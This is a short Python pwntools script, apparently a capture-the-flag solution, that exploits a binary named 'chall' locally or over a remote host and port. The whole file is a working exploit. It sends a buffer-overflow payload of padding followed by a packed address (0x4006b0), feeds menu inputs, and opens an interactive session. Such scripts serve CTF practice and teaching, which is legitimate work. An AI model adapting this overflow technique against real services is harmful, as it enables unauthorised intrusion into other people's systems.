from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
exe = context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def check():
    chall.interactive()
    exit()

def main():
    payload = b'x' + b'\x00' * 0x3c + p(0x4006b0, _arch = 32)
    chall.sendline(payload)
    chall.sendline(b'x')
    chall.sendline(b'2')
    chall.sendline(b'4')
    chall.sendline(b'5')
    check()

if __name__ == "__main__":
    main()
